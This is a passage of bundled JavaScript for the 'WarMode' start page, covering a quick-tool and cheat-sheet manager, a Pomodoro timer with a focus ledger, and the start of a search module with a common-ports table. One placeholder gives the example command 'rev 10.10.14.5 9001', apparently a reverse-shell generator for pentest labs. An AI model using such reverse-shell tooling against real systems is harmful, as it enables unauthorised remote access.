    const wrap = createElement('div', {
      className: 'q-chip-wrap',
      dataset: { idx: String(idx) },
      draggable: isEditMode ? 'true' : 'false',
    });

    const btn = createElement('button', {
      type: 'button',
      className: 'q-chip',
      textContent: tool.label,
      title: isEditMode ? `Click to edit '${tool.cmd}'` : `Command: ${tool.cmd}`,
      'aria-label': isEditMode ? `Edit ${tool.label}` : `Run ${tool.label}`,
    });

    btn.onclick = () => {
      if (isEditMode) {
        openToolModal(idx);
      } else if (tool.mode === 'fill') {
        fillQuickCmd(tool.cmd);
      } else {
        runQuickCmd(tool.cmd);
      }
    };

    const delBtn = createElement('button', {
      type: 'button',
      className: 'delete-btn del-tool-btn',
      textContent: '×',
      title: `Remove ${tool.label}`,
      'aria-label': `Remove ${tool.label}`,
    });

    delBtn.onclick = (e) => {
      e.stopPropagation();
      deleteQuickTool(idx);
    };

    if (isEditMode) {
      wrap.addEventListener('dragstart', function (e) {
        dragToolIdx = parseInt(this.dataset.idx, 10);
        if (e.dataTransfer) e.dataTransfer.effectAllowed = 'move';
        setTimeout(() => this.classList.add('dragging'), 0);
      });
      wrap.addEventListener('dragover', (e) => {
        e.preventDefault();
        wrap.classList.add('drag-over');
      });
      wrap.addEventListener('dragleave', () => wrap.classList.remove('drag-over'));
      wrap.addEventListener('drop', function (e) {
        e.preventDefault();
        wrap.classList.remove('drag-over');
        const targetIdx = parseInt(this.dataset.idx, 10);
        if (dragToolIdx === null || dragToolIdx === targetIdx) return;

        const tools = store.get('QUICK_TOOLS');
        if (dragToolIdx < 0 || dragToolIdx >= tools.length) return;
        const [moved] = tools.splice(dragToolIdx, 1);
        if (!moved) return;
        const insertAt = Math.max(0, Math.min(targetIdx, tools.length));
        tools.splice(insertAt, 0, moved);
        dragToolIdx = null;
        store.set('QUICK_TOOLS', tools);
      });
      wrap.addEventListener('dragend', function () {
        this.classList.remove('dragging');
        dragToolIdx = null;
        document.querySelectorAll('.q-chip-wrap.drag-over').forEach(el => el.classList.remove('drag-over'));
      });
    }

    wrap.appendChild(btn);
    wrap.appendChild(delBtn);
    frag.appendChild(wrap);
  });

  bar.appendChild(frag);

  const addBtn = createElement('button', {
    type: 'button',
    className: 'edit-toggle add-tool-btn',
    innerHTML: '+ Tool / Cheat',
    title: 'Create your own Cheat-Sheet or Instant Tool',
  });

  addBtn.onclick = () => openToolModal(null);
  bar.appendChild(addBtn);
}

function deleteQuickTool(idx) {
  const quickTools = store.get('QUICK_TOOLS');
  const removed = quickTools.splice(idx, 1)[0];
  store.set('QUICK_TOOLS', quickTools);
  showToast(`Removed ${removed ? removed.label : 'tool'}`);
}

function setToolModalMode(mode) {
  currentToolModalMode = mode;
  document.getElementById('tt-cheat-btn').classList.toggle('active', mode === 'cheat');
  document.getElementById('tt-cmd-btn').classList.toggle('active', mode === 'cmd');
  const keyInput = document.getElementById('tool-key-input');
  const contentInput = document.getElementById('tool-content-input');

  if (mode === 'cheat') {
    keyInput.placeholder = "Cheat Key (e.g., rust -> runs 'cheat rust')";
    contentInput.style.display = 'block';
  } else {
    keyInput.placeholder = "Command to Run/Fill (e.g., pomo 45, rev 10.10.14.5 9001, gh )";
    contentInput.style.display = 'none';
  }
}

function openToolModal(editIdx = null, forceCheatKey = null) {
  const modal = document.getElementById('tool-modal');
  const idxInput = document.getElementById('tool-edit-idx');
  const lblInput = document.getElementById('tool-label-input');
  const keyInput = document.getElementById('tool-key-input');
  const contentInput = document.getElementById('tool-content-input');
  const quickTools = store.get('QUICK_TOOLS');
  const cheatSheets = store.get('CHEATS');

  idxInput.value = editIdx !== null && editIdx !== undefined ? String(editIdx) : '';

  if (forceCheatKey) {
    setToolModalMode('cheat');
    const existingIdx = quickTools.findIndex(t => t.cmd.toLowerCase() === `cheat ${forceCheatKey.toLowerCase()}`);
    idxInput.value = existingIdx >= 0 ? String(existingIdx) : '';
    lblInput.value = existingIdx >= 0 ? quickTools[existingIdx].label : `📋 ${forceCheatKey.toUpperCase()}`;
    keyInput.value = forceCheatKey.toLowerCase();
    contentInput.value = cheatSheets[forceCheatKey.toLowerCase()] || '';
  } else if (editIdx !== null && quickTools[editIdx]) {
    const item = quickTools[editIdx];
    lblInput.value = item.label;
    if (item.cmd.toLowerCase().startsWith('cheat ')) {
      const cKey = item.cmd.slice(6).trim().toLowerCase();
      setToolModalMode('cheat');
      keyInput.value = cKey;
      contentInput.value = cheatSheets[cKey] || '';
    } else {
      setToolModalMode('cmd');
      keyInput.value = item.cmd;
      contentInput.value = '';
    }
  } else {
    setToolModalMode('cheat');
    lblInput.value = '';
    keyInput.value = '';
    contentInput.value = '';
  }

  prepareModal('tool-modal');
  modal.classList.add('show');
  lblInput.focus();
}

function closeToolModal() {
  const modal = document.getElementById('tool-modal');
  if (modal) {
    modal.classList.remove('show');
    restoreModal('tool-modal');
  }
}

function saveCustomTool() {
  const editIdxStr = document.getElementById('tool-edit-idx').value;
  const label = document.getElementById('tool-label-input').value.trim();
  const rawKey = document.getElementById('tool-key-input').value;
  const content = document.getElementById('tool-content-input').value.trim();
  const keyTrimmed = rawKey.trim();

  if (!label || !keyTrimmed) {
    showToast('Please fill in both Label and Key/Command');
    return;
  }

  const cheatSheets = store.get('CHEATS');
  const quickTools = store.get('QUICK_TOOLS');
  const editIdx = editIdxStr === '' ? null : parseInt(editIdxStr, 10);

  if (currentToolModalMode === 'cheat') {
    const cleanKey = keyTrimmed
      .replace(/^cheat\s+/i, '')
      .toLowerCase()
      .replace(/\s+/g, '_')
      .replace(/[^a-z0-9_\-]/g, '');

    if (!cleanKey) {
      showToast('Cheat key must contain letters or numbers');
      return;
    }

    cheatSheets[cleanKey] = content || `${label.toUpperCase()} CHEAT-SHEET:\n• Add your commands here`;
    store.set('CHEATS', cheatSheets);

    const toolObj = { label, mode: 'run', cmd: `cheat ${cleanKey}` };
    if (editIdx !== null && quickTools[editIdx]) {
      quickTools[editIdx] = toolObj;
    } else {
      const existing = quickTools.findIndex(t => t.cmd.toLowerCase() === `cheat ${cleanKey}`);
      if (existing >= 0) quickTools[existing] = toolObj;
      else quickTools.push(toolObj);
    }
    store.set('QUICK_TOOLS', quickTools);
    closeToolModal();
    runQuickCmd(`cheat ${cleanKey}`);
    showToast(`✔ Saved Cheat-Sheet: cheat ${cleanKey}`);
  } else {
    // A trailing space in the raw (untrimmed) input means "prefill the search
    // box" rather than "run immediately" — e.g. "gh " or "b64 ".
    const isFill = /\s$/.test(rawKey);
    const cmd = isFill ? keyTrimmed + ' ' : keyTrimmed;
    const toolObj = { label, mode: isFill ? 'fill' : 'run', cmd };

    if (editIdx !== null && quickTools[editIdx]) {
      quickTools[editIdx] = toolObj;
    } else {
      const existing = quickTools.findIndex(t => t.cmd.trim() === keyTrimmed);
      if (existing >= 0) quickTools[existing] = toolObj;
      else quickTools.push(toolObj);
    }
    store.set('QUICK_TOOLS', quickTools);
    closeToolModal();
    if (!isFill) runQuickCmd(cmd);
    else fillQuickCmd(cmd);
    showToast(`✔ Saved Instant Tool: ${label}`);
  }
}

function runQuickCmd(cmdText) {
  const q = document.getElementById('q');
  if (!q) return;
  q.value = cmdText;
  handleSearch(new Event('submit'));
}

function fillQuickCmd(prefixText) {
  const q = document.getElementById('q');
  if (!q) return;
  closeCheatOverlay();
  q.value = prefixText;
  q.focus();
}

function editCurrentCheatSheet() {
  const cheatKey = getActiveCheatKey();
  if (cheatKey) {
    openToolModal(null, cheatKey);
  }
}
    exports["initTools"] = initTools;
    exports["renderQuickTools"] = renderQuickTools;
    exports["setToolModalMode"] = setToolModalMode;
    exports["openToolModal"] = openToolModal;
    exports["closeToolModal"] = closeToolModal;
    exports["saveCustomTool"] = saveCustomTool;
    exports["runQuickCmd"] = runQuickCmd;
    exports["fillQuickCmd"] = fillQuickCmd;
    exports["editCurrentCheatSheet"] = editCurrentCheatSheet;
  });

  __def("timer", function (module, exports, __req) {
    "use strict";
    var core = __req("core");
    var showToast = core.showToast;
    var dayKey = core.dayKey;
    var storage = __req("storage");
    var store = storage.store;
    var readWithLegacy = storage.readWithLegacy;
    var scratchpad = __req("scratchpad");
    var renderPomoChart = scratchpad.renderPomoChart;
    var widget = __req("widget");
    var checkDailyHabitReset = widget.checkDailyHabitReset;

/**
 * Timer Module - Pomodoro, Day Progress & Focus Minutes Ledger
 *
 * Timing strategy: the Pomodoro is driven by WALL-CLOCK time, not by
 * decrementing a counter once per second. Browsers throttle background-tab
 * timers (sometimes to ~1/minute), which would make a decrement-based timer
 * run long. By recording the start instant and computing the remaining time
 * from Date.now() on every tick, the countdown stays accurate regardless of
 * throttling.
 *
 * Persistence: the full session state (startMs, duration, plannedDurationMs,
 * label, status, remainingMs) is written to localStorage on every change. On
 * init the session is restored and, if it was running, the correct remaining
 * time is recomputed from timestamps.
 *
 * Multi-tab: state changes are broadcast on a BroadcastChannel and the
 * window `storage` event is observed, so the same timer never runs twice
 * across tabs and all tabs stay in sync.
 *
 * Focus ledger: separates full Pomodoro session count (>= 15 min) from actual
 * focus minutes so short sessions still record minutes without inflating the
 * Pomodoro session counter.
 */






const POMO_CHANNEL = 'warmode-pomo';
const STATUS_IDLE = 'idle';
const STATUS_RUNNING = 'running';
const STATUS_PAUSED = 'paused';
const STATUS_COMPLETED = 'completed';

/** Minimum duration (in minutes) required to count as a full Pomodoro session. */
const MIN_POMO_SESSION_MINUTES = 15;

let pomodoroTimer = null;
let clockLoopStarted = false;
let broadcastChannel = null;
let silencingBroadcast = false;
let storageListenerBound = false;
let visibilityListenerBound = false;
let lastKnownDay = dayKey(new Date());

let state = {
  startMs: 0,
  duration: 0,
  plannedDurationMs: 0,
  label: 'POMODORO',
  status: STATUS_IDLE,
  remainingMs: 0,
};

function defaultState() {
  return {
    startMs: 0,
    duration: 0,
    plannedDurationMs: 0,
    label: 'POMODORO',
    status: STATUS_IDLE,
    remainingMs: 0,
  };
}

function sanitizeTimerState(raw) {
  if (!raw || typeof raw !== 'object') return defaultState();
  const status = [STATUS_IDLE, STATUS_RUNNING, STATUS_PAUSED, STATUS_COMPLETED].includes(raw.status)
    ? raw.status
    : STATUS_IDLE;
  const label = typeof raw.label === 'string' && raw.label ? raw.label : 'POMODORO';
  const startMs = Number.isFinite(raw.startMs) && raw.startMs >= 0 ? raw.startMs : 0;
  const duration = Number.isFinite(raw.duration) && raw.duration > 0 ? raw.duration : 0;
  const plannedDurationMs = Number.isFinite(raw.plannedDurationMs) && raw.plannedDurationMs > 0
    ? raw.plannedDurationMs
    : duration;
  const remainingMs = Number.isFinite(raw.remainingMs) && raw.remainingMs >= 0 ? raw.remainingMs : 0;

  // Guard against corrupt running/paused states missing timing data.
  if (status === STATUS_RUNNING && (startMs <= 0 || duration <= 0)) {
    return defaultState();
  }
  if (status === STATUS_PAUSED && remainingMs <= 0) {
    return defaultState();
  }

  return { startMs, duration, plannedDurationMs, label, status, remainingMs };
}

function loadState() {
  try {
    const raw = store.get('POMO_STATE');
    state = sanitizeTimerState(raw);
  } catch (e) {
    console.error('Warmode: failed to load timer state', e);
    state = defaultState();
  }
  return state;
}

function saveState() {
  try {
    store.set('POMO_STATE', state);
  } catch (e) {
    console.error('Warmode: failed to save timer state', e);
  }
  broadcastState();
}

function getChannel() {
  if (!broadcastChannel && typeof BroadcastChannel !== 'undefined') {
    try {
      broadcastChannel = new BroadcastChannel(POMO_CHANNEL);
      broadcastChannel.onmessage = (ev) => {
        if (silencingBroadcast) return;
        const msg = ev && ev.data;
        if (!msg || !msg.state) return;
        const incoming = sanitizeTimerState(msg.state);
        const same =
          incoming.status === state.status &&
          incoming.label === state.label &&
          incoming.duration === state.duration &&
          Math.abs((incoming.startMs || 0) - (state.startMs || 0)) < 1000 &&
          Math.abs(incoming.remainingMs - state.remainingMs) < 1000;
        if (!same) {
          state = incoming;
          stopInterval();
          renderFromState();
          if (incoming.status === STATUS_RUNNING) startInterval();
        }
      };
    } catch (e) {
      broadcastChannel = null;
    }
  }
  return broadcastChannel;
}

function broadcastState() {
  const ch = getChannel();
  if (!ch) return;
  silencingBroadcast = true;
  try { ch.postMessage({ type: 'pomo-state', state }); } catch (e) { /* best effort */ }
  setTimeout(() => { silencingBroadcast = false; }, 50);
}

/** Remaining whole seconds derived from the stored wall-clock state. */
function remainingSeconds(nowMs = Date.now()) {
  if (state.status !== STATUS_RUNNING) return Math.max(0, Math.round(state.remainingMs / 1000));
  const elapsed = Math.max(0, nowMs - state.startMs);
  return Math.max(0, Math.round((state.duration - elapsed) / 1000));
}

function formatClock(totalSeconds) {
  const mins = Math.floor(totalSeconds / 60).toString().padStart(2, '0');
  const secs = (totalSeconds % 60).toString().padStart(2, '0');
  return `⏱ ${mins}:${secs}`;
}

function stopInterval() {
  if (pomodoroTimer) {
    clearInterval(pomodoroTimer);
    pomodoroTimer = null;
  }
}

function startInterval() {
  stopInterval();
  pomodoroTimer = setInterval(() => {
    const remaining = remainingSeconds();
    if (remaining <= 0) {
      finishPomodoro();
      return;
    }
    renderClock(remaining);
  }, 1000);
}

function renderClock(seconds) {
  const clockElem = document.getElementById('clock-display');
  const text = formatClock(seconds);
  if (clockElem) clockElem.innerText = text;
  document.title = text + ' · WarMode';
}

function renderSysStatus() {
  const sysStatus = document.getElementById('sys-status');
  if (!sysStatus) return;
  sysStatus.hidden = false;
  if (state.status === STATUS_IDLE || state.status === STATUS_COMPLETED) {
    const n = getPomoCount();
    if (n > 0) {
      sysStatus.innerText = `🍅 ${n} today`;
      sysStatus.style.color = 'var(--color-success)';
    } else {
      sysStatus.innerText = '⏱ Focus';
      sysStatus.style.color = 'var(--color-text-secondary)';
    }
    renderFocusPopover();
    return;
  }
  const mins = Math.max(1, Math.round((state.plannedDurationMs || state.duration) / 60000));
  const suffix = state.status === STATUS_PAUSED ? ' · PAUSED' : '';
  sysStatus.innerText = `[${state.label}: ${mins}m${suffix}]`;
  sysStatus.style.color = state.label === 'BREAK' ? 'var(--color-primary)' : 'var(--color-warning)';
  renderFocusPopover();
}

function getLedgerSummary() {
  const ledger = store.get('FOCUS_LEDGER') || {};
  const today = dayKey(new Date());
  const daily = (ledger.totals && ledger.totals.daily && ledger.totals.daily[today]) || { sessions: 0, minutes: 0 };
  const overall = (ledger.totals && ledger.totals.overall) || { sessions: 0, minutes: 0 };
  return {
    todayMinutes: Math.round(Number(daily.minutes) || 0),
    todaySessions: Number(daily.sessions) || 0,
    totalMinutes: Math.round(Number(overall.minutes) || 0),
    totalSessions: Number(overall.sessions) || 0,
  };
}

function renderFocusPopover() {
  const pop = document.getElementById('focus-popover');
  if (!pop || !pop.classList.contains('show')) return;
  const stats = getLedgerSummary();
  const isRunning = state.status === STATUS_RUNNING;
  const isPaused = state.status === STATUS_PAUSED;

  pop.innerHTML = `
    <div class="fp-header">
      <span>⏱ FOCUS TIMER & LEDGER</span>
      <button type="button" class="close-pill" data-fp-act="close">×</button>
    </div>
    <div class="fp-presets">
      <button type="button" class="fp-btn" data-fp-min="25" data-fp-lbl="POMODORO">🍅 25m Focus</button>
      <button type="button" class="fp-btn" data-fp-min="50" data-fp-lbl="POMODORO">⚡ 50m Deep</button>
      <button type="button" class="fp-btn" data-fp-min="5" data-fp-lbl="BREAK">☕ 5m Break</button>
      <button type="button" class="fp-btn" data-fp-min="15" data-fp-lbl="BREAK">🌿 15m Break</button>
    </div>
    <form class="fp-custom" data-fp-form="1">
      <input type="number" min="1" max="180" value="30" aria-label="Custom focus minutes" placeholder="Min">
      <button type="submit" class="fp-btn">Start</button>
    </form>
    ${(isRunning || isPaused) ? `
      <div class="fp-actions">
        <button type="button" class="fp-btn" data-fp-act="toggle">${isRunning ? '⏸ Pause' : '▶ Resume'}</button>
        <button type="button" class="fp-btn danger" data-fp-act="reset">↺ Reset</button>
      </div>
    ` : ''}
    <div class="fp-stats">
      <span>Today: ${stats.todayMinutes}m (${stats.todaySessions}🍅)</span>
      <span>Total: ${stats.totalMinutes}m</span>
    </div>
  `;

  pop.onclick = (e) => {
    const btn = e.target.closest('button');
    if (!btn) return;
    if (btn.dataset.fpAct === 'close') {
      closeFocusPopover();
      return;
    }
    if (btn.dataset.fpAct === 'toggle') {
      togglePomodoro();
      return;
    }
    if (btn.dataset.fpAct === 'reset') {
      resetPomodoro();
      return;
    }
    if (btn.dataset.fpMin) {
      const mins = parseInt(btn.dataset.fpMin, 10) || 25;
      const lbl = btn.dataset.fpLbl || 'POMODORO';
      startCustomPomodoro(mins, lbl);
      closeFocusPopover();
    }
  };

  const form = pop.querySelector('form[data-fp-form]');
  if (form) {
    form.onsubmit = (e) => {
      e.preventDefault();
      const input = form.querySelector('input');
      const mins = Math.min(180, Math.max(1, parseInt(input?.value, 10) || 25));
      startCustomPomodoro(mins, 'POMODORO');
      closeFocusPopover();
    };
  }
}

function closeFocusPopover() {
  const pop = document.getElementById('focus-popover');
  const btn = document.getElementById('sys-status');
  if (pop) pop.classList.remove('show');
  if (btn) btn.setAttribute('aria-expanded', 'false');
}

function toggleFocusPopover(e) {
  if (e && e.stopPropagation) e.stopPropagation();
  const pop = document.getElementById('focus-popover');
  const btn = document.getElementById('sys-status');
  if (!pop) return;
  const willShow = !pop.classList.contains('show');
  pop.classList.toggle('show', willShow);
  if (btn) btn.setAttribute('aria-expanded', String(willShow));
  if (willShow) renderFocusPopover();
}

function renderFromState() {
  renderSysStatus();
  if (state.status === STATUS_RUNNING) {
    renderClock(remainingSeconds());
  } else if (state.status === STATUS_PAUSED) {
    renderClock(Math.round(state.remainingMs / 1000));
  } else {
    dateTime();
    const clockElem = document.getElementById('clock-display');
    if (clockElem) clockElem.innerText = new Date().toLocaleTimeString();
    document.title = 'WarMode';
  }
  renderPomoChart();
}

function initTimer() {
  updateDay();
  setInterval(updateDay, 60000);
  loadState();
  getChannel();

  if (!storageListenerBound) {
    storageListenerBound = true;
    window.addEventListener('storage', (ev) => {
      if (!ev || ev.key !== 'warmode_pomo_state') return;
      try {
        const incoming = sanitizeTimerState(JSON.parse(ev.newValue || 'null'));
        if (incoming) {
          state = incoming;
          stopInterval();
          renderFromState();
          if (incoming.status === STATUS_RUNNING) startInterval();
        }
      } catch (e) { /* ignore malformed cross-tab state */ }
    });
  }

  if (!visibilityListenerBound && typeof document !== 'undefined' && typeof document.addEventListener === 'function') {
    visibilityListenerBound = true;
    document.addEventListener('visibilitychange', () => {
      if (document.visibilityState !== 'visible') return;
      const today = dayKey(new Date());
      if (today !== lastKnownDay) {
        lastKnownDay = today;
        updateDay();
        checkDailyHabitReset();
        renderPomoChart();
      }
    });
  }

  stopInterval();
  if (state.status === STATUS_RUNNING) {
    if (remainingSeconds() <= 0) {
      finishPomodoro();
      return;
    }
    renderFromState();
    startInterval();
  } else {
    renderFromState();
  }
}

/** One-second live clock when no Pomodoro is active (only if #clock-display is visible). */
function dateTime() {
  const clockElem = document.getElementById('clock-display');
  if (!clockElem || clockElem.hidden) return;
  if (state.status === STATUS_IDLE || state.status === STATUS_COMPLETED) {
    clockElem.innerText = new Date().toLocaleTimeString();
  }
  if (!clockLoopStarted) {
    clockLoopStarted = true;
    setInterval(() => {
      if (state.status === STATUS_IDLE || state.status === STATUS_COMPLETED) {
        const el = document.getElementById('clock-display');
        if (el && !el.hidden) el.innerText = new Date().toLocaleTimeString();
      }
    }, 1000);
  }
}

function updateDay() {
  const n = new Date();
  const today = dayKey(n);
  if (today !== lastKnownDay) {
    lastKnownDay = today;
    checkDailyHabitReset();
    renderSysStatus();
    renderPomoChart();
  }
  const p = Math.round((n - new Date(n.getFullYear(), n.getMonth(), n.getDate())) / 864e5 * 100);
  const bar = document.getElementById('dp-bar'), txt = document.getElementById('dp-txt');
  if (bar) bar.style.width = p + '%';
  if (txt) txt.textContent = 'Day ' + p + '%';
}

function getPomoCount(dateObj = new Date()) {
  return +readWithLegacy('warmode_pomo_' + dayKey(dateObj)) || 0;
}

function bumpPomo() {
  const key = 'warmode_pomo_' + dayKey(new Date());
  const n = getPomoCount() + 1;
  try { localStorage.setItem(key, String(n)); } catch (e) { /* best effort */ }
}

/**
 * Pure helper to append a completed focus session into the focus ledger.
 * Separates full Pomodoro session count (>= MIN_POMO_SESSION_MINUTES) from
 * actual focus minutes.
 */
function appendFocusLedger(ledger, { durationMs, label = 'POMODORO', completedAt = Date.now(), date = dayKey(new Date(completedAt)) }) {
  const base = (ledger && typeof ledger === 'object') ? ledger : {};
  const sessions = Array.isArray(base.sessions) ? base.sessions.slice() : [];
  const overall = (base.totals && base.totals.overall)
    ? { sessions: Number(base.totals.overall.sessions) || 0, minutes: Number(base.totals.overall.minutes) || 0 }
    : { sessions: 0, minutes: 0 };
  const dailyMap = (base.totals && base.totals.daily && typeof base.totals.daily === 'object')
    ? { ...base.totals.daily }
    : {};

  const safeDurationMs = Number.isFinite(durationMs) && durationMs > 0 ? durationMs : 0;
  const minutes = Math.round((safeDurationMs / 60000) * 10) / 10;
  const countsAsFullSession = minutes >= MIN_POMO_SESSION_MINUTES;

  const entry = {
    id: (typeof crypto !== 'undefined' && typeof crypto.randomUUID === 'function')
      ? crypto.randomUUID()
      : String(completedAt),
    label,
    durationMs: safeDurationMs,
    minutes,
    countedAsPomodoro: countsAsFullSession,
    completedAt,
    date,
  };

  sessions.push(entry);
  overall.minutes = Math.round((overall.minutes + minutes) * 10) / 10;
  if (countsAsFullSession) overall.sessions += 1;

  const prevDay = dailyMap[date] || { sessions: 0, minutes: 0 };
  dailyMap[date] = {
    sessions: (Number(prevDay.sessions) || 0) + (countsAsFullSession ? 1 : 0),
    minutes: Math.round(((Number(prevDay.minutes) || 0) + minutes) * 10) / 10,
  };

  return {
    sessions,
    totals: { overall, daily: dailyMap },
  };
}

function recordFocusSession() {
  if (state.label !== 'POMODORO') return { countedAsPomodoro: false, minutes: 0 };
  const now = Date.now();
  const date = dayKey(new Date(now));
  const durationMs = state.plannedDurationMs || state.duration || 25 * 60 * 1000;
  const minutes = Math.round((durationMs / 60000) * 10) / 10;
  const countedAsPomodoro = minutes >= MIN_POMO_SESSION_MINUTES;

  try {
    const ledger = store.get('FOCUS_LEDGER');
    const updated = appendFocusLedger(ledger, {
      durationMs,
      label: state.label,
      completedAt: now,
      date,
    });
    store.set('FOCUS_LEDGER', updated);
  } catch (e) {
    console.error('Warmode: failed to record focus session', e);
  }

  if (countedAsPomodoro) bumpPomo();
  return { countedAsPomodoro, minutes };
}

/** Request notification permission at most once, when a user starts a session. */
let notificationPermissionAsked = false;

function ensureNotificationPermission() {
  if (notificationPermissionAsked) return;
  if (typeof Notification === 'undefined') return;
  notificationPermissionAsked = true;
  if (Notification.permission === 'default') {
    try {
      const p = Notification.requestPermission();
      if (p && typeof p.catch === 'function') p.catch(() => {});
    } catch (e) { /* denied/unavailable */ }
  }
}

function showCompletionNotification() {
  if (typeof Notification === 'undefined') return;
  if (Notification.permission === 'default') {
    ensureNotificationPermission();
  }
  if (Notification.permission !== 'granted') return;
  try {
    new Notification(
      state.label === 'BREAK' ? '☕ Break complete' : '🍅 Focus session complete',
      {
        body: state.label === 'BREAK'
          ? 'Your break is over. Ready for WarMode.'
          : 'Your focus session finished. Take a well-earned break.',
        icon: 'favicons-warmode/favicon-32x32.png',
        tag: 'warmode-pomodoro-complete',
        renotify: false,
      }
    );
  } catch (e) { /* notifications blocked */ }
}

function playCompletionChime() {
  try {
    const Ctor = window.AudioContext || window.webkitAudioContext;
    if (!Ctor) return;
    const ctx = new Ctor();
    if (ctx.state === 'suspended' && typeof ctx.resume === 'function') {
      ctx.resume().catch(() => {});
    }
    [528, 660, 792].forEach((freq, idx) => {
      const osc = ctx.createOscillator();
      const gain = ctx.createGain();
      osc.type = 'sine';
      osc.frequency.value = freq;
      gain.gain.setValueAtTime(0.001, ctx.currentTime + idx * 0.18);
      gain.gain.exponentialRampToValueAtTime(0.12, ctx.currentTime + idx * 0.18 + 0.04);
      gain.gain.exponentialRampToValueAtTime(0.0001, ctx.currentTime + idx * 0.18 + 1.1);
      osc.connect(gain);
      gain.connect(ctx.destination);
      osc.start(ctx.currentTime + idx * 0.18);
      osc.stop(ctx.currentTime + idx * 0.18 + 1.15);
    });
    setTimeout(() => {
      if (typeof ctx.close === 'function') ctx.close().catch(() => {});
    }, 2000);
  } catch (e) {}
}

function finishPomodoro() {
  stopInterval();
  const completedLabel = state.label;
  const sessionStartMs = state.startMs;

  // Guard against duplicate recording when multiple open tabs finish together.
  let alreadyRecordedByAnotherTab = false;
  if (sessionStartMs > 0) {
    try {
      const persisted = JSON.parse(localStorage.getItem('warmode_pomo_state') || 'null');
      if (persisted && persisted.status === STATUS_COMPLETED && persisted.startMs === sessionStartMs) {
        alreadyRecordedByAnotherTab = true;
      }
    } catch (e) { /* ignore */ }
  }

  state.status = STATUS_COMPLETED;
  state.remainingMs = 0;
  saveState();
  if (!alreadyRecordedByAnotherTab) {
    if (completedLabel !== 'BREAK') {
      recordFocusSession();
    }
    playCompletionChime();
    showCompletionNotification();
    showToast(completedLabel === 'BREAK'
      ? '☕ Break complete! Ready for WarMode.'
      : '🍅 Focus session complete! Take a 5m break.');
  }
  renderSysStatus();
  document.title = 'WarMode';
  renderPomoChart();
}

/**
 * Start (or restart) a Pomodoro session. Idempotent: calling while already
 * running resets to the new duration without spawning a second interval.
 */
function startCustomPomodoro(minutes = 25, label = 'POMODORO') {
  stopInterval();
  const durationMs = Math.max(1000, Math.round(minutes * 60 * 1000));
  state = {
    startMs: Date.now(),
    duration: durationMs,
    plannedDurationMs: durationMs,
    label,
    status: STATUS_RUNNING,
    remainingMs: durationMs,
  };
  ensureNotificationPermission();
  saveState();
  renderSysStatus();
  renderClock(remainingSeconds());
  startInterval();
  showToast(`🍅 ${minutes}m ${label === 'BREAK' ? 'Break' : 'Focus'} session started`);
}

/** Pause a running session, snapshotting remaining time. */
function pausePomodoro() {
  if (state.status !== STATUS_RUNNING) return;
  const remaining = remainingSeconds() * 1000;
  state.status = STATUS_PAUSED;
  state.remainingMs = remaining;
  state.startMs = 0;
  stopInterval();
  saveState();
  renderSysStatus();
  renderClock(Math.round(state.remainingMs / 1000));
  showToast('Timer paused');
}

/** Resume a paused session from its exact remaining time. */
function resumePomodoro() {
  if (state.status !== STATUS_PAUSED) return;
  const rem = Math.max(1000, state.remainingMs);
  state.status = STATUS_RUNNING;
  state.duration = rem;
  state.startMs = Date.now();
  saveState();
  renderSysStatus();
  renderClock(remainingSeconds());
  startInterval();
  showToast('Timer resumed');
}

/** Reset to idle, discarding any in-progress session. */
function resetPomodoro() {
  stopInterval();
  state = defaultState();
  saveState();
  renderSysStatus();
  dateTime();
  document.title = 'WarMode';
  renderPomoChart();
  showToast('Timer reset');
}

function togglePomodoro() {
  if (state.status === STATUS_RUNNING) {
    pausePomodoro();
    return;
  }
  if (state.status === STATUS_PAUSED) {
    resumePomodoro();
    return;
  }
  startCustomPomodoro(25, 'POMODORO');
}

function resetStatus() {
  renderSysStatus();
  if (state.status === STATUS_IDLE || state.status === STATUS_COMPLETED) {
    document.title = 'WarMode';
  }
  renderPomoChart();
}

function getPomodoroState() {
  return {
    isPomodoroActive: state.status === STATUS_RUNNING,
    pomodoroSeconds: remainingSeconds(),
    label: state.label,
    status: state.status,
    remainingMs: state.status === STATUS_RUNNING ? remainingSeconds() * 1000 : state.remainingMs,
    plannedDurationMs: state.plannedDurationMs,
  };
}


    exports["MIN_POMO_SESSION_MINUTES"] = MIN_POMO_SESSION_MINUTES;
    exports["sanitizeTimerState"] = sanitizeTimerState;
    exports["renderFocusPopover"] = renderFocusPopover;
    exports["closeFocusPopover"] = closeFocusPopover;
    exports["toggleFocusPopover"] = toggleFocusPopover;
    exports["initTimer"] = initTimer;
    exports["appendFocusLedger"] = appendFocusLedger;
    exports["startCustomPomodoro"] = startCustomPomodoro;
    exports["pausePomodoro"] = pausePomodoro;
    exports["resumePomodoro"] = resumePomodoro;
    exports["resetPomodoro"] = resetPomodoro;
    exports["togglePomodoro"] = togglePomodoro;
    exports["resetStatus"] = resetStatus;
    exports["getPomodoroState"] = getPomodoroState;
    exports["STATUS_IDLE"] = STATUS_IDLE;
    exports["STATUS_RUNNING"] = STATUS_RUNNING;
    exports["STATUS_PAUSED"] = STATUS_PAUSED;
    exports["STATUS_COMPLETED"] = STATUS_COMPLETED;
  });

  __def("search", function (module, exports, __req) {
    "use strict";
    var storage = __req("storage");
    var store = storage.store;
    var restoreDefaultSites = storage.restoreDefaultSites;
    var core = __req("core");
    var escapeHTML = core.escapeHTML;
    var showToast = core.showToast;
    var copyText = core.copyText;
    var isSafeUrl = core.isSafeUrl;
    var expandVars = core.expandVars;
    var theme = __req("theme");
    var openLink = theme.openLink;
    var toggleThemeModal = theme.toggleThemeModal;
    var applyThemeByQuery = theme.applyThemeByQuery;
    var overlay = __req("overlay");
    var showOverlay = overlay.showOverlay;
    var closeCheatOverlay = overlay.closeCheatOverlay;
    var timer = __req("timer");
    var startCustomPomodoro = timer.startCustomPomodoro;
    var focus = __req("focus");
    var setFocus = focus.setFocus;
    var clearFocus = focus.clearFocus;
    var widget = __req("widget");
    var parsePriority = widget.parsePriority;
    var shortcuts = __req("shortcuts");
    var toggleShortcutsModal = shortcuts.toggleShortcutsModal;

/**
 * Search Module - Omnibox, command handling
 */










let omniSelectedIndex = -1;
let currentOmniItems = [];
let lastModifierEvent = null;
const cmdHistory = [];
let historyIndex = -1;

const commonPorts = {
  "20": "FTP Data", "21": "FTP Control", "22": "SSH", "23": "Telnet",
  "25": "SMTP", "53": "DNS", "67": "DHCP", "69": "TFTP", "80": "HTTP",
  "88": "Kerberos", "110": "POP3", "111": "RPCbind", "135": "MS-RPC",
  "139": "NetBIOS", "143": "IMAP", "161": "SNMP", "389": "LDAP",
  "443": "HTTPS", "445": "SMB", "514": "Syslog", "636": "LDAPS",
